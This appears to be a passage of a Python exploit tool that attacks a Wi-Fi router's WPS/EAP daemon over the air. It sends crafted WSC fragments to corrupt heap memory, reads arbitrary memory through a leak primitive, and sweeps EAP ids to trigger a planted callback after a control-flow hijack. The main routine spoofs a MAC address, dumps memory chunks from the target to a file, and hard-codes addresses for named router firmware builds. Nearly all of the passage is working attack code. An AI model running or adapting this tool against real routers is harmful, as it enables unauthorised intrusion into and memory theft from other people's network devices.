                raise ValueError("completion prefix leaves an invalid extension length")
            at = len(self.completion_prefix)
            payload[at:at + 4] = _u32((self.completion_tail_attr << 16) | ext_len)
        lo = 0x804 - PAYLOAD_SKEW
        payload[lo:lo + 4] = _u32(value)

        self.t.drain()
        await self.send(_wsc(self.bump(), bytes(payload[:first]), declared=0xFFFF, mf=True))
        ev = await (self.fack_any() if self.resync else self.fack())
        if ev is None or ev.eap is None:
            return None
        if self.resync:
            self.tx_id = ev.eap.eap_id
            self.last_id = ev.eap.eap_id
            self.resynced = True
        await self.send(_wsc(self.bump(), bytes(payload[first:]), mf=True))
        ev = await self.fack()
        if ev is None or ev.eap is None:
            return None
        stage2 = _u32(target - FRAG_MAX) + _u32(FRAG_MAX + length)
        await self.send(_wsc(self.bump(), stage2, mf=True))
        ev = await self.fack()
        if ev is None or ev.eap is None:
            return None
        self.t.drain()
        await self.send(_wsc(self.bump(), b"", opcode=M.WSC_FRAG_ACK))
        lev = await self.leak(self.tx_id, length)
        if lev is None or lev.eap is None:
            return None
        return bytes(lev.eap.raw_wsc_attrs)


async def trigger_sweep(send, start_id, *, wait=0.6, reassoc=None, log=None,
                        first=5, second=5, identities=3) -> int:
    """Fire a spread of EAP ids at a planted callback instead of one computed id.

    Once ``send_data`` (or ``parse_msg``) points at staged code, *any* frame the
    daemon accepts drives the callback. That makes brute-forcing the trigger id
    more robust than computing it: after a dropped frame our counter can sit
    behind the daemon's, and a single computed id then misses entirely.

    Three ranges, with a re-association in the middle -- the association path
    drives daemon callbacks on its own, which no EAP frame gives you:

        N+1  .. N+5     WSC_MSG, no MF, 16 zero bytes
        re-assoc        optional ``reassoc`` awaitable
        N+10 .. N+14    same as the first range
        N+20 .. N+22    EAP-Response/Identity

    Returns the number of frames sent. Nothing is verified here: callers must
    still read the result back, because silence after a hijack and a dropped
    frame are indistinguishable on the air.
    """
    sent = 0
    base = start_id & 0xFF

    async def fire(frame: bytes) -> None:
        nonlocal sent
        await send(frame)
        sent += 1
        await asyncio.sleep(max(wait, 0.05) / 10)

    for i in range(first):
        await fire(_wsc((base + 1 + i) & 0xFF, b"\x00" * 16))
    if reassoc is not None:
        try:
            await reassoc()
        except Exception as exc:      # a failed re-assoc is not fatal here
            if log:
                log(f"[-] trigger sweep: re-association failed: {exc}")
    for i in range(second):
        await fire(_wsc((base + 10 + i) & 0xFF, b"\x00" * 16))
    for i in range(identities):
        await fire(M.eap_identity_response((base + 20 + i) & 0xFF))
    if log:
        log(f"[*] trigger sweep: {sent} frames over three id ranges")
    return sent


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    start = args.start
    chunks = []
    try:
        await iface.set_channel(ap.channel)
        if not await assoc.associate(attempts=3):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        ident, wsc, early = await enter_wps(transport, send)
        print(f"[*] wps session: identity={ident} start={wsc} early={early}")
        if early is not None or wsc is None:
            print("[-] no WPS session")
            return 1
        reader = Reader(transport, send, args.wait, print, session_id=wsc, debug=args.debug)

        async def resession() -> bool:
            """Re-associate, re-enter WPS and reseed ``reader`` in place.

            ``session_started`` resets the id counter and the dead flag, so the
            same Reader can outlive many WPS sessions.
            """
            if not await assoc.associate(attempts=2):
                print(f"[-] re-assoc failed: {assoc.fail_reason}")
                return False
            ident, new_wsc, early = await enter_wps(transport, send)
            if early is not None or new_wsc is None:
                print(f"[-] could not open a WPS session (early={early})")
                return False
            reader.session_started(new_wsc)
            return True

        if args.mcdev:
            # ensure_clean, not reset(): the mcdev probe runs before any read,
            # but it still has to know whether the session survived.
            if not await reader.ensure_clean(resession):
                print("[-] could not reach a clean session before mc_dev resolve")
                return 1
            try:
                tail = await reader.read(TAIL_ADDR, 64)
            except (RuntimeError, ValueError) as exc:
                print(f"[-] tail read refused: {exc}")
                return 1
            if not tail or len(tail) < MC_DEV_OFF + 4:
                print("[-] could not read the struct tail for mc_dev")
                return 1
            start = int.from_bytes(tail[MC_DEV_OFF:MC_DEV_OFF + 4], "big")
            print(f"[*] mc_dev = 0x{start:x} (tail read at 0x{TAIL_ADDR:x})")
            if args.offset:
                start += args.offset
                print(f"[*] offset +0x{args.offset:x} -> 0x{start:x}")
            if not HEAP_LO <= start < HEAP_HI:
                print(f"[-] mc_dev target 0x{start:x} is outside the WLAN heap "
                      f"(0x{HEAP_LO:x}..0x{HEAP_HI - 1:x}); stopping")
                return 1
        print(f"[*] dumping 0x{start:x} +{args.chunks} x {args.length} bytes")
        for i in range(args.chunks):
            target = start + i * args.length
            if target < FRAG_MAX or target + args.length > 0x100000000:
                # Pre-checked here rather than letting read() raise: chunks
                # already collected are still worth writing out.
                print(f"[-] chunk {i} at 0x{target:x} is outside the readable range "
                      f"(0x{FRAG_MAX:x}..0xffffffff); stopping")
                break
            data = None
            for attempt in (0, 1):
                if attempt:
                    print(f"[*] retry chunk {i} after {args.retry_pause:.0f}s")
                    await asyncio.sleep(args.retry_pause)
                if not await reader.ensure_clean(resession):
                    print(f"[-] no clean session at chunk {i} (attempt {attempt})")
                    continue
                try:
                    data = await reader.read(target, args.length)
                except ValueError as exc:
                    print(f"[-] chunk {i} rejected: {exc}; stopping")
                    break
                except RuntimeError as exc:
                    print(f"[-] chunk {i} read refused: {exc}")
                    data = None
                if data:
                    break
            if not data:
                print(f"[-] chunk {i} at 0x{target:x} failed; stopping")
                break
            chunks.append((target, data))
            head = data[:16].hex()
            print(f"[+] 0x{target:08x}  {len(data)}B  {head}")
            if len(data) < args.length:
                print(f"[!] chunk {i} came back short ({len(data)} of {args.length}); "
                      "later chunks sit early in the file -- trust the printed "
                      "addresses, not the file offsets")
        if chunks:
            out = capture_path("dump", args.ssid, start, when=str(int(time.time())))
            with open(out, "wb") as f:
                for target, data in chunks:
                    f.write(data)
            print(f"[=] saved {sum(len(d) for _, d in chunks)} bytes from "
                  f"0x{chunks[0][0]:x}..0x{chunks[-1][0] + len(chunks[-1][1]) - 1:x} to {out}")
        return 0 if len(chunks) == args.chunks else 1
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    global FRAGS_ADDR, TAIL_ADDR
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="")
    parser.add_argument("--frags", type=lambda s: int(s, 0), default=FRAGS_ADDR,
                        help="frags_received address for this build "
                             "(default 0x81f0cfac = EVW32C; CGA2121E r5714 = 0x823e0a5c)")
    parser.add_argument("--start", type=lambda s: int(s, 0), default=0)
    parser.add_argument("--mcdev", action="store_true",
                        help="read mc_dev from the struct tail, then dump there")
    parser.add_argument("--offset", type=lambda s: int(s, 0), default=0,
                        help="bytes added to mc_dev before dumping")
    parser.add_argument("--chunks", type=int, default=12)
    parser.add_argument("--length", type=int, default=DEFAULT_LEN)
    parser.add_argument("--wait", type=float, default=4.0)
    parser.add_argument("--retry-pause", type=float, default=8.0,
                        help="seconds before the single retry of a failed chunk")
    parser.add_argument("--debug", action="store_true")
    args = parser.parse_args()
    FRAGS_ADDR = args.frags
    TAIL_ADDR = FRAGS_ADDR + 0x800
    if not args.start and not args.mcdev:
        parser.error("--start or --mcdev required")
    if args.chunks < 1:
        parser.error("--chunks must be at least 1")
    if not 1 <= args.length < FRAG_MAX:
        parser.error("--length must be between 1 and 1397 (frag_size must fall through the guard)")
    if args.start:
        # Validate the whole requested range up front. Otherwise an address
        # that only fails on the last chunk aborts the run after the radio work
        # is done and throws away every chunk already captured.
        if args.start < FRAG_MAX:
            parser.error(f"--start must be at least 0x{FRAG_MAX:x}: "
                         "each read rewrites 32 bytes just below the target")
        end = args.start + args.chunks * args.length
        if end > 0x100000000:
            parser.error(f"--start + --chunks x --length reaches 0x{end:x}, "
                         "past the 32-bit address space")
    if args.length > MAX_CAPPED_LEN:
        print(f"[*] note: --length {args.length} makes frag_size "
              f"{1398 + args.length} > 2048; some builds reject that at frag2 "
              "(use --length 512 on those)")
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
